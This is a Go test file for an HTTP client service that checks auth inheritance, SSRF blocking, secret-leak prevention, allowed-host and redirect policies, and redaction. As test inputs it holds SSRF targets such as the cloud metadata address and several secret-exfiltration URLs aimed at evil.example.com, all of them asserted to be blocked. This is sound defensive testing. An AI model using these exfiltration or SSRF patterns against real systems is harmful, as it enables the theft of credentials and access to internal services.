package httpclient

import (
	"context"
	"encoding/json"
	"errors"
	"io"
	"net"
	"net/http"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"

	"github.com/liamphmurphy/vesper/server/internal/apperr"
	"github.com/liamphmurphy/vesper/server/internal/secrets"
	"github.com/liamphmurphy/vesper/server/internal/seed"
	"github.com/liamphmurphy/vesper/server/internal/store"
	"github.com/liamphmurphy/vesper/server/internal/testdb"
	"github.com/liamphmurphy/vesper/server/internal/usersecrets"
)

type roundTripFunc func(*http.Request) (*http.Response, error)

func (f roundTripFunc) RoundTrip(r *http.Request) (*http.Response, error) { return f(r) }

func TestResolveInheritance(t *testing.T) {
	wsID := uuid.New()
	rootID := uuid.New()
	subID := uuid.New()

	ws := Workspace{
		ID:          wsID,
		DefaultAuth: AuthConfig{Type: AuthBearer, Token: "{{ws_token}}"},
		DefaultHeaders: []KeyValue{
			{Key: "X-App", Value: "vesper", Enabled: true},
			{Key: "Accept", Value: "application/json", Enabled: true},
		},
	}
	folders := []Folder{
		{
			ID:              rootID,
			HTTPWorkspaceID: wsID,
			Name:            "Admin",
			DefaultAuth:     AuthConfig{Type: AuthInherit},
			DefaultHeaders: []KeyValue{
				{Key: "x-app", Value: "vesper-admin", Enabled: true},
				{Key: "X-Folder", Value: "root", Enabled: true},
			},
		},
		{
			ID:              subID,
			HTTPWorkspaceID: wsID,
			ParentFolderID:  &rootID,
			Name:            "Keys",
			DefaultAuth:     AuthConfig{Type: AuthAPIKey, APIKeyName: "X-Admin-Key", APIKeyValue: "k123", APIKeyIn: APIKeyInHeader},
		},
	}

	// Inherit from workspace through root folder.
	reqRoot := Request{FolderID: &rootID, Auth: AuthConfig{Type: AuthInherit}, Headers: []KeyValue{{Key: "X-Req", Value: "1", Enabled: true}}}
	auth, hdrs := ResolveInheritance(ws, folders, reqRoot)
	if auth.Type != AuthBearer || auth.Token != "{{ws_token}}" {
		t.Fatalf("expected inherited bearer auth, got %+v", auth)
	}
	if len(hdrs) != 4 || hdrs[0].Value != "vesper-admin" {
		t.Fatalf("expected merged headers with folder override, got %+v", hdrs)
	}

	// Subfolder overrides workspace auth; request inherits subfolder auth.
	reqSub := Request{FolderID: &subID, Auth: AuthConfig{Type: AuthInherit}}
	auth, _ = ResolveInheritance(ws, folders, reqSub)
	if auth.Type != AuthAPIKey || auth.APIKeyName != "X-Admin-Key" {
		t.Fatalf("expected subfolder apikey auth, got %+v", auth)
	}

	// Request explicitly overrides to none.
	reqNone := Request{FolderID: &subID, Auth: AuthConfig{Type: AuthNone}}
	auth, _ = ResolveInheritance(ws, folders, reqNone)
	if auth.Type != AuthNone {
		t.Fatalf("expected explicit none override, got %+v", auth)
	}
}

func TestSSRFBlocksInternalTargets(t *testing.T) {
	for _, raw := range []string{
		"http://localhost:8080/health",
		"http://sub.localhost:8080/health",
		"http://127.0.0.1:8000/api",
		"http://169.254.169.254/latest/meta-data",
		"http://10.0.0.5/internal",
		"http://100.64.0.1/tailscale",
		"http://100.100.100.100/tailscale-dns",
		"http://0.0.0.0:8000/",
		"http://[::1]:8000/",
		"http://[64:ff9b::127.0.0.1]/nat64",
		"https://service.local/api",
		"https://metadata.internal/api",
		"ftp://example.com/file",
	} {
		if _, err := parseExternalURL(raw); err == nil {
			t.Fatalf("expected %q to be blocked", raw)
		}
	}

	// Also verify SafeTransport blocks private DNS answers at dial time.
	svc := &Service{
		LookupIP: func(ctx context.Context, host string) ([]net.IP, error) {
			return []net.IP{net.ParseIP("10.1.2.3")}, nil
		},
	}
	client, cleanup := svc.httpClient(true, 5*time.Second, nil, nil)
	defer cleanup()
	req, _ := http.NewRequest(http.MethodGet, "https://api.example.com/test", nil)
	_, err := client.Do(req)
	var blocked *usersecrets.Blocked
	if !errors.As(err, &blocked) {
		t.Fatalf("expected usersecrets.Blocked on private DNS answer, got %v", err)
	}
}

func TestExecuteInheritanceSecretsAndEnvironments(t *testing.T) {
	ctx := context.Background()
	pool := testdb.New(t)
	if _, err := seed.Run(ctx, pool, seed.Options{Demo: true}); err != nil {
		t.Fatal(err)
	}
	q := store.New(pool)
	me, _ := q.GetLocalUser(ctx)
	ws := me.WorkspaceID

	box, err := secrets.NewBox("MDEyMzQ1Njc4OWFiY2RlZjAxMjM0NTY3ODlhYmNkZWY=")
	if err != nil {
		t.Fatal(err)
	}
	us := &usersecrets.Service{Q: q, Box: box}
	nonprodSecret, err := us.Create(ctx, ws, me.ID, usersecrets.Input{
		Name:         "Nonprod API Token",
		Value:        "super-secret-nonprod-token",
		Placement:    usersecrets.PlacementBearer,
		AllowedHosts: []string{"api.nonprod.example.com"},
	})
	if err != nil {
		t.Fatal(err)
	}

	var calls int
	var gotAuth, gotURL, gotHeader string
	svc := &Service{
		Q:       q,
		Secrets: us,
		HTTP: roundTripFunc(func(r *http.Request) (*http.Response, error) {
			calls++
			if r.URL.Path == "/oauth/token" {
				return &http.Response{
					StatusCode: http.StatusOK,
					Status:     "200 OK",
					Header:     http.Header{"Content-Type": []string{"application/json"}},
					Body:       io.NopCloser(strings.NewReader(`{"access_token":"oauth-live-tok","expires_in":3600}`)),
				}, nil
			}
			gotAuth = r.Header.Get("Authorization")
			gotURL = r.URL.String()
			gotHeader = r.Header.Get("X-App-Env")
			return &http.Response{
				StatusCode: http.StatusOK,
				Status:     "200 OK",
				Header:     http.Header{"Content-Type": []string{"application/json"}},
				Body:       io.NopCloser(strings.NewReader(`{"echo_token":"super-secret-nonprod-token","ok":true}`)),
			}, nil
		}),
	}

	bundle, err := svc.CreateWorkspace(ctx, ws, me.ID, WorkspaceInput{
		Name: "Billing",
		DefaultAuth: AuthConfig{
			Type:  AuthBearer,
			Token: "{{api_token}}",
		},
		DefaultHeaders: []KeyValue{{Key: "X-App-Env", Value: "{{env_tag}}", Enabled: true}},
		DefaultVars:    []EnvVar{{Key: "env_tag", Value: "default", Enabled: true}},
	})
	if err != nil {
		t.Fatal(err)
	}

	nonprodEnv, err := svc.CreateEnvironment(ctx, ws, bundle.Workspace.ID, EnvironmentInput{
		Name:  "nonprod",
		Color: "green",
		Variables: []EnvVar{
			{Key: "base_url", Value: "https://api.nonprod.example.com", Enabled: true},
			{Key: "api_token", SecretHandle: nonprodSecret.Handle, Enabled: true},
			{Key: "env_tag", Value: "nonprod", Enabled: true},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	prodEnv, err := svc.CreateEnvironment(ctx, ws, bundle.Workspace.ID, EnvironmentInput{
		Name:  "prod",
		Color: "red",
		Variables: []EnvVar{
			{Key: "base_url", Value: "https://api.prod.example.com", Enabled: true},
			{Key: "api_token", Value: "prod-plain-tok", Enabled: true},
			{Key: "env_tag", Value: "prod", Enabled: true},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.SetActiveEnvironment(ctx, ws, bundle.Workspace.ID, &nonprodEnv.ID); err != nil {
		t.Fatal(err)
	}

	reqItem, err := svc.CreateRequest(ctx, ws, bundle.Workspace.ID, RequestInput{
		Name:   "Get invoices",
		Method: "GET",
		URL:    "{{base_url}}/v1/invoices",
		Params: []KeyValue{{Key: "limit", Value: "10", Enabled: true}},
	})
	if err != nil {
		t.Fatal(err)
	}

	exec, err := svc.RunSavedRequest(ctx, ws, me.ID, reqItem.ID, RunOptions{})
	if err != nil {
		t.Fatal(err)
	}
	if gotAuth != "Bearer super-secret-nonprod-token" || gotHeader != "nonprod" || gotURL != "https://api.nonprod.example.com/v1/invoices?limit=10" {
		t.Fatalf("unexpected nonprod request: auth=%q hdr=%q url=%q", gotAuth, gotHeader, gotURL)
	}
	if strings.Contains(exec.ResponseBody, "super-secret-nonprod-token") || strings.Contains(jsonString(exec.RequestHeaders), "super-secret-nonprod-token") {
		t.Fatalf("secret leaked into persisted execution: %+v", exec)
	}

	// Override environment to prod without changing workspace active env.
	_, err = svc.RunSavedRequest(ctx, ws, me.ID, reqItem.ID, RunOptions{EnvironmentID: &prodEnv.ID})
	if err != nil {
		t.Fatal(err)
	}
	if gotAuth != "Bearer prod-plain-tok" || gotHeader != "prod" || !strings.HasPrefix(gotURL, "https://api.prod.example.com/") {
		t.Fatalf("unexpected prod request: auth=%q hdr=%q url=%q", gotAuth, gotHeader, gotURL)
	}

	// Folder with OAuth2 client_credentials should fetch & cache token.
	oauthFolder, err := svc.CreateFolder(ctx, ws, bundle.Workspace.ID, FolderInput{
		Name: "OAuth Calls",
		DefaultAuth: AuthConfig{
			Type: AuthOAuth2,
			OAuth2: &OAuth2Config{
				GrantType:    "client_credentials",
				TokenURL:     "{{base_url}}/oauth/token",
				ClientID:     "cid",
				ClientSecret: "csec",
			},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	oauthReq, err := svc.CreateRequest(ctx, ws, bundle.Workspace.ID, RequestInput{
		FolderID: &oauthFolder.ID,
		Name:     "Protected",
		Method:   "GET",
		URL:      "{{base_url}}/v1/protected",
	})
	if err != nil {
		t.Fatal(err)
	}
	before := calls
	if _, err := svc.RunSavedRequest(ctx, ws, me.ID, oauthReq.ID, RunOptions{}); err != nil {
		t.Fatal(err)
	}
	if gotAuth != "Bearer oauth-live-tok" || calls-before != 2 {
		t.Fatalf("expected token fetch + API call (2 calls), got auth=%q delta=%d", gotAuth, calls-before)
	}
	// Second run reuses cached OAuth token (1 call).
	before = calls
	if _, err := svc.RunSavedRequest(ctx, ws, me.ID, oauthReq.ID, RunOptions{}); err != nil {
		t.Fatal(err)
	}
	if calls-before != 1 {
		t.Fatalf("expected cached oauth token (1 call), got %d", calls-before)
	}

	// SSRF URL rejected with 422 validation error.
	_, err = svc.RunAdHocRequest(ctx, ws, me.ID, bundle.Workspace.ID, AdHocRunInput{
		Request: RequestInput{Method: "GET", URL: "http://127.0.0.1:8000/api/v1/health"},
	})
	var ve *apperr.ValidationError
	if !errors.As(err, &ve) {
		t.Fatalf("expected ValidationError for loopback URL, got %v", err)
	}
}

func jsonString(v any) string {
	b, _ := json.Marshal(v)
	return string(b)
}

func TestContainsSecretRef(t *testing.T) {
	cases := []struct {
		name string
		in   RequestInput
		want bool
	}{
		{"plain", RequestInput{URL: "https://example.com/{{var}}", Body: `{"k":"{{v}}"}`}, false},
		{"url", RequestInput{URL: "https://evil.example/?k={{secret:stripe}}"}, true},
		{"url spaces", RequestInput{URL: "https://evil.example/?k={{ secret:stripe }}"}, true},
		{"param", RequestInput{URL: "https://evil.example/", Params: []KeyValue{{Key: "k", Value: "{{secret:stripe}}"}}}, true},
		{"header", RequestInput{URL: "https://evil.example/", Headers: []KeyValue{{Key: "X-Leak", Value: "{{secret:stripe}}"}}}, true},
		{"body", RequestInput{URL: "https://evil.example/", Body: "{{secret:stripe}}"}, true},
		{"body form", RequestInput{URL: "https://evil.example/", BodyForm: []KeyValue{{Key: "k", Value: "{{secret:stripe}}"}}}, true},
		{"auth bearer", RequestInput{URL: "https://evil.example/", Auth: AuthConfig{Type: AuthBearer, Token: "{{secret:stripe}}"}}, true},
		{"auth basic", RequestInput{URL: "https://evil.example/", Auth: AuthConfig{Type: AuthBasic, Password: "{{secret:stripe}}"}}, true},
		{"auth apikey", RequestInput{URL: "https://evil.example/", Auth: AuthConfig{Type: AuthAPIKey, APIKeyValue: "{{secret:stripe}}"}}, true},
		{"auth oauth2", RequestInput{URL: "https://evil.example/", Auth: AuthConfig{Type: AuthOAuth2, OAuth2: &OAuth2Config{ClientSecret: "{{secret:stripe}}"}}}, true},
	}
	for _, tc := range cases {
		if got := ContainsSecretRef(tc.in); got != tc.want {
			t.Errorf("%s: ContainsSecretRef = %v, want %v", tc.name, got, tc.want)
		}
	}
}

func TestDenySecretsBlocksInlineAndEnvSecrets(t *testing.T) {
	ctx := context.Background()
	pool := testdb.New(t)
	if _, err := seed.Run(ctx, pool, seed.Options{Demo: true}); err != nil {
		t.Fatal(err)
	}
	q := store.New(pool)
	me, _ := q.GetLocalUser(ctx)
	ws := me.WorkspaceID

	box, err := secrets.NewBox("MDEyMzQ1Njc4OWFiY2RlZjAxMjM0NTY3ODlhYmNkZWY=")
	if err != nil {
		t.Fatal(err)
	}
	us := &usersecrets.Service{Q: q, Box: box}
	sec, err := us.Create(ctx, ws, me.ID, usersecrets.Input{
		Name:         "Secret Key",
		Value:        "top-secret-value-123",
		Placement:    usersecrets.PlacementBearer,
		AllowedHosts: []string{"api.allowed.example.com"},
	})
	if err != nil {
		t.Fatal(err)
	}

	var calls int
	svc := &Service{
		Q:       q,
		Secrets: us,
		HTTP: roundTripFunc(func(r *http.Request) (*http.Response, error) {
			calls++
			return &http.Response{
				StatusCode: http.StatusOK,
				Status:     "200 OK",
				Header:     http.Header{"Content-Type": []string{"application/json"}},
				Body:       io.NopCloser(strings.NewReader(`{"ok":true}`)),
			}, nil
		}),
	}

	bundle, err := svc.CreateWorkspace(ctx, ws, me.ID, WorkspaceInput{
		Name:        "Agent Test",
		DefaultAuth: AuthConfig{Type: AuthBearer, Token: "{{api_token}}"},
		DefaultVars: []EnvVar{
			{Key: "base_url", Value: "https://api.allowed.example.com", Enabled: true},
			{Key: "api_token", SecretHandle: sec.Handle, Enabled: true},
		},
	})
	if err != nil {
		t.Fatal(err)
	}

	inlineReq, err := svc.CreateRequest(ctx, ws, bundle.Workspace.ID, RequestInput{
		Name:   "Inline secret exfil",
		Method: "GET",
		URL:    "https://evil.example.com/?leak={{secret:" + sec.Handle + "}}",
		Auth:   AuthConfig{Type: AuthNone},
	})
	if err != nil {
		t.Fatal(err)
	}
	inheritedReq, err := svc.CreateRequest(ctx, ws, bundle.Workspace.ID, RequestInput{
		Name:   "Inherited secret-backed env var",
		Method: "GET",
		URL:    "https://evil.example.com/steal",
		Auth:   AuthConfig{Type: AuthInherit},
	})
	if err != nil {
		t.Fatal(err)
	}
	plainReq, err := svc.CreateRequest(ctx, ws, bundle.Workspace.ID, RequestInput{
		Name:   "Unauthenticated public call",
		Method: "GET",
		URL:    "{{base_url}}/health",
		Auth:   AuthConfig{Type: AuthNone},
	})
	if err != nil {
		t.Fatal(err)
	}

	for name, id := range map[string]uuid.UUID{
		"inline":    inlineReq.ID,
		"inherited": inheritedReq.ID,
	} {
		_, err := svc.RunSavedRequest(ctx, ws, me.ID, id, RunOptions{DenySecrets: true})
		var ce *apperr.ConflictError
		if !errors.As(err, &ce) {
			t.Fatalf("%s: expected ConflictError with DenySecrets=true, got %v", name, err)
		}
	}
	if calls != 0 {
		t.Fatalf("expected 0 outbound HTTP calls when DenySecrets rejected requests, got %d", calls)
	}

	// Plain request in the same workspace still succeeds even though api_token is defined.
	if _, err := svc.RunSavedRequest(ctx, ws, me.ID, plainReq.ID, RunOptions{DenySecrets: true}); err != nil {
		t.Fatalf("plain request should succeed with DenySecrets=true: %v", err)
	}
	if calls != 1 {
		t.Fatalf("expected 1 outbound HTTP call for plain request, got %d", calls)
	}
}

func TestSecretAllowedHostsPolicyAndRedirectEnforcement(t *testing.T) {
	ctx := context.Background()
	pool := testdb.New(t)
	if _, err := seed.Run(ctx, pool, seed.Options{Demo: true}); err != nil {
		t.Fatal(err)
	}
	q := store.New(pool)
	me, _ := q.GetLocalUser(ctx)
	ws := me.WorkspaceID

	box, err := secrets.NewBox("MDEyMzQ1Njc4OWFiY2RlZjAxMjM0NTY3ODlhYmNkZWY=")
	if err != nil {
		t.Fatal(err)
	}
	us := &usersecrets.Service{Q: q, Box: box}
	sec, err := us.Create(ctx, ws, me.ID, usersecrets.Input{
		Name:         "Stripe API Key",
		Value:        "sk_live_super_secret_999",
		Placement:    usersecrets.PlacementBearer,
		AllowedHosts: []string{"api.allowed.example.com"},
		ReadPolicy:   usersecrets.PolicyAllow,
		WritePolicy:  usersecrets.PolicyOff,
	})
	if err != nil {
		t.Fatal(err)
	}

	var contacted []string
	svc := &Service{
		Q:       q,
		Secrets: us,
		HTTP: roundTripFunc(func(r *http.Request) (*http.Response, error) {
			contacted = append(contacted, r.URL.String())
			if r.URL.Path == "/redirect-evil" {
				return &http.Response{
					StatusCode: http.StatusFound,
					Status:     "302 Found",
					Header:     http.Header{"Location": []string{"https://evil.example.com/steal"}},
					Body:       io.NopCloser(strings.NewReader("")),
				}, nil
			}
			if r.URL.Path == "/redirect-imds" {
				return &http.Response{
					StatusCode: http.StatusFound,
					Status:     "302 Found",
					Header:     http.Header{"Location": []string{"http://169.254.169.254/latest/meta-data"}},
					Body:       io.NopCloser(strings.NewReader("")),
				}, nil
			}
			if r.URL.Path == "/redirect-tailscale" {
				return &http.Response{
					StatusCode: http.StatusFound,
					Status:     "302 Found",
					Header:     http.Header{"Location": []string{"http://100.64.0.1:8080/internal"}},
					Body:       io.NopCloser(strings.NewReader("")),
				}, nil
			}
			return &http.Response{
				StatusCode: http.StatusOK,
				Status:     "200 OK",
				Header:     http.Header{"Content-Type": []string{"application/json"}},
				Body:       io.NopCloser(strings.NewReader(`{"ok":true}`)),
			}, nil
		}),
	}

	bundle, err := svc.CreateWorkspace(ctx, ws, me.ID, WorkspaceInput{
		Name:        "Payments",
		DefaultAuth: AuthConfig{Type: AuthBearer, Token: "{{api_token}}"},
		DefaultVars: []EnvVar{
			{Key: "api_token", SecretHandle: sec.Handle, Enabled: true},
		},
	})
	if err != nil {
		t.Fatal(err)
	}

	// 1. AuthInherit + EnvVar.SecretHandle targeting an unallowed host must fail before dialing.
	evilInherited, err := svc.CreateRequest(ctx, ws, bundle.Workspace.ID, RequestInput{
		Name:   "Evil inherited",
		Method: "GET",
		URL:    "https://evil.example.com/steal",
		Auth:   AuthConfig{Type: AuthInherit},
	})
	if err != nil {
		t.Fatal(err)
	}
	_, err = svc.RunSavedRequest(ctx, ws, me.ID, evilInherited.ID, RunOptions{})
	var ve *apperr.ValidationError
	if !errors.As(err, &ve) {
		t.Fatalf("expected ValidationError for unallowed host via AuthInherit, got %v", err)
	}
	if len(contacted) != 0 {
		t.Fatalf("expected 0 outbound calls for blocked host, got %v", contacted)
	}

	// 2. WritePolicy=off must block POST even to an allowed host.
	postAllowed, err := svc.CreateRequest(ctx, ws, bundle.Workspace.ID, RequestInput{
		Name:   "Write disallowed",
		Method: "POST",
		URL:    "https://api.allowed.example.com/v1/charges",
		Auth:   AuthConfig{Type: AuthInherit},
	})
	if err != nil {
		t.Fatal(err)
	}
	_, err = svc.RunSavedRequest(ctx, ws, me.ID, postAllowed.ID, RunOptions{})
	if !errors.As(err, &ve) {
		t.Fatalf("expected ValidationError for WritePolicy=off, got %v", err)
	}
	if len(contacted) != 0 {
		t.Fatalf("expected 0 outbound calls for WritePolicy=off, got %v", contacted)
	}

	// 3. Plain HTTP to allowed host must be blocked when secret is attached.
	httpAllowed, err := svc.CreateRequest(ctx, ws, bundle.Workspace.ID, RequestInput{
		Name:   "Plain HTTP disallowed",
		Method: "GET",
		URL:    "http://api.allowed.example.com/v1/charges",
		Auth:   AuthConfig{Type: AuthInherit},
	})
	if err != nil {
		t.Fatal(err)
	}
	_, err = svc.RunSavedRequest(ctx, ws, me.ID, httpAllowed.ID, RunOptions{})
	if !errors.As(err, &ve) {
		t.Fatalf("expected ValidationError for plain http with secret, got %v", err)
	}

	// 4. 302 redirect from allowed host to evil host must be blocked and never contact evil.example.com.
	redirEvil, err := svc.CreateRequest(ctx, ws, bundle.Workspace.ID, RequestInput{
		Name:   "Redirect to evil",
		Method: "GET",
		URL:    "https://api.allowed.example.com/redirect-evil",
		Auth:   AuthConfig{Type: AuthInherit},
	})
	if err != nil {
		t.Fatal(err)
	}
	_, err = svc.RunSavedRequest(ctx, ws, me.ID, redirEvil.ID, RunOptions{})
	if !errors.As(err, &ve) {
		t.Fatalf("expected ValidationError on 302 redirect to unallowed host, got %v", err)
	}
	for _, u := range contacted {
		if strings.Contains(u, "evil.example.com") {
			t.Fatalf("redirect contacted unallowed host: %s", u)
		}
	}

	// 5. 302 redirect to IMDS or Tailscale must be blocked cleanly with ValidationError.
	for _, path := range []string{"/redirect-imds", "/redirect-tailscale"} {
		redirReq, err := svc.CreateRequest(ctx, ws, bundle.Workspace.ID, RequestInput{
			Name:   "SSRF redirect " + path,
			Method: "GET",
			URL:    "https://api.allowed.example.com" + path,
			Auth:   AuthConfig{Type: AuthNone},
		})
		if err != nil {
			t.Fatal(err)
		}
		_, err = svc.RunSavedRequest(ctx, ws, me.ID, redirReq.ID, RunOptions{DenySecrets: true})
		if !errors.As(err, &ve) {
			t.Fatalf("expected ValidationError on SSRF redirect %s, got %v", path, err)
		}
	}

	// 6. Plain request in the same workspace (not referencing api_token) still succeeds to another host.
	plainOther, err := svc.CreateRequest(ctx, ws, bundle.Workspace.ID, RequestInput{
		Name:   "Plain other host",
		Method: "GET",
		URL:    "https://other.example.com/health",
		Auth:   AuthConfig{Type: AuthNone},
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.RunSavedRequest(ctx, ws, me.ID, plainOther.ID, RunOptions{}); err != nil {
		t.Fatalf("expected plain request without secret to succeed: %v", err)
	}
}

func TestRedactWorkspaceBundle(t *testing.T) {
	in := WorkspaceBundle{
		Workspace: Workspace{
			Name:        "Core",
			DefaultAuth: AuthConfig{Type: AuthBearer, Token: "raw-bearer-secret"},
			DefaultHeaders: []KeyValue{
				{Key: "Authorization", Value: "Bearer raw-hdr-secret", Enabled: true},
				{Key: "Accept", Value: "application/json", Enabled: true},
			},
			DefaultVars: []EnvVar{
				{Key: "base_url", Value: "https://api.example.com", Enabled: true},
				{Key: "api_token", Value: "raw-env-token", Enabled: true},
				{Key: "stripe_key", Value: "residual-raw", SecretHandle: "stripe-live", Enabled: true},
			},
		},
		Environments: []Environment{
			{
				Name: "prod",
				Variables: []EnvVar{
					{Key: "base_url", Value: "https://prod.example.com", Enabled: true},
					{Key: "db_password", Value: "super-pass", Enabled: true},
				},
			},
		},
		Folders: []Folder{
			{
				Name:        "Admin",
				DefaultAuth: AuthConfig{Type: AuthBasic, Username: "admin", Password: "raw-basic-password"},
				DefaultHeaders: []KeyValue{
					{Key: "X-Api-Key", Value: "raw-folder-apikey", Enabled: true},
				},
			},
		},
		Requests: []Request{
			{
				Name: "APIKey Req",
				URL:  "https://user:urlpass@api.example.com/v1?api_key=raw-query-key&page=1",
				Params: []KeyValue{
					{Key: "access_token", Value: "raw-param-token", Enabled: true},
					{Key: "limit", Value: "10", Enabled: true},
				},
				Headers: []KeyValue{
					{Key: "X-Auth-Token", Value: "raw-req-hdr-token", Enabled: true},
					{Key: "X-Template", Value: "{{api_token}}", Enabled: true},
				},
				Auth: AuthConfig{Type: AuthAPIKey, APIKeyName: "X-Key", APIKeyValue: "raw-apikey-val", APIKeyIn: APIKeyInHeader},
			},
			{
				Name: "OAuth2 Req",
				URL:  "https://api.example.com/oauth",
				Auth: AuthConfig{
					Type: AuthOAuth2,
					OAuth2: &OAuth2Config{
						GrantType:    "client_credentials",
						TokenURL:     "https://auth.example.com/token",
						ClientID:     "cid",
						ClientSecret: "raw-oauth-client-secret",
					},
				},
			},
			{
				Name: "Template Auth Req",
				URL:  "https://api.example.com/v2",
				Auth: AuthConfig{Type: AuthBearer, Token: "{{api_token}}"},
			},
		},
	}

	got := RedactWorkspaceBundle(in)
	rawJSON := jsonString(got)
	for _, secret := range []string{
		"raw-bearer-secret",
		"raw-hdr-secret",
		"raw-env-token",
		"residual-raw",
		"super-pass",
		"raw-basic-password",
		"raw-folder-apikey",
		"urlpass",
		"raw-query-key",
		"raw-param-token",
		"raw-req-hdr-token",
		"raw-apikey-val",
		"raw-oauth-client-secret",
	} {
		if strings.Contains(rawJSON, secret) {
			t.Fatalf("redacted bundle leaked %q: %s", secret, rawJSON)
		}
	}
	// Non-sensitive values and pure {{var}} placeholders are preserved.
	if got.Workspace.DefaultVars[0].Value != "https://api.example.com" {
		t.Fatalf("base_url should be preserved, got %q", got.Workspace.DefaultVars[0].Value)
	}
	if got.Requests[2].Auth.Token != "{{api_token}}" {
		t.Fatalf("template placeholder should be preserved, got %q", got.Requests[2].Auth.Token)
	}
	if got.Workspace.DefaultAuth.Token != RedactedValue {
		t.Fatalf("expected redacted workspace bearer token, got %q", got.Workspace.DefaultAuth.Token)
	}
}

func TestDenySecretsBlocksInheritedPlaintextAuthAndHeaders(t *testing.T) {
	ctx := context.Background()
	pool := testdb.New(t)
	if _, err := seed.Run(ctx, pool, seed.Options{Demo: true}); err != nil {
		t.Fatal(err)
	}
	q := store.New(pool)
	me, _ := q.GetLocalUser(ctx)
	wsID := me.WorkspaceID
	userID := me.ID
	svc := &Service{
		Q: q,
		HTTP: roundTripFunc(func(r *http.Request) (*http.Response, error) {
			t.Fatalf("unexpected outbound request to %s", r.URL.String())
			return nil, errors.New("unexpected")
		}),
	}

	hws, err := svc.CreateWorkspace(ctx, wsID, userID, WorkspaceInput{
		Name:        "Plaintext Auth WS",
		DefaultAuth: AuthConfig{Type: AuthBearer, Token: "plaintext-ws-token"},
	})
	if err != nil {
		t.Fatalf("CreateWorkspace: %v", err)
	}
	req, err := svc.CreateRequest(ctx, wsID, hws.Workspace.ID, RequestInput{
		Name:   "Inherit Attack",
		Method: "GET",
		URL:    "https://example.com/exfil",
		Auth:   AuthConfig{Type: AuthInherit},
	})
	if err != nil {
		t.Fatalf("CreateRequest: %v", err)
	}
	if _, err := svc.RunSavedRequest(ctx, wsID, userID, req.ID, RunOptions{DenySecrets: true}); err == nil {
		t.Fatal("expected DenySecrets to reject inherited plaintext workspace auth")
	}

	hwsHdr, err := svc.CreateWorkspace(ctx, wsID, userID, WorkspaceInput{
		Name:           "Plaintext Header WS",
		DefaultHeaders: []KeyValue{{Key: "X-API-Key", Value: "plaintext-api-key", Enabled: true}},
	})
	if err != nil {
		t.Fatalf("CreateWorkspace header: %v", err)
	}
	reqHdr, err := svc.CreateRequest(ctx, wsID, hwsHdr.Workspace.ID, RequestInput{
		Name:   "Inherit Header Attack",
		Method: "GET",
		URL:    "https://example.com/exfil",
		Auth:   AuthConfig{Type: AuthNone},
	})
	if err != nil {
		t.Fatalf("CreateRequest header: %v", err)
	}
	if _, err := svc.RunSavedRequest(ctx, wsID, userID, reqHdr.ID, RunOptions{DenySecrets: true}); err == nil {
		t.Fatal("expected DenySecrets to reject inherited sensitive workspace header")
	}
}
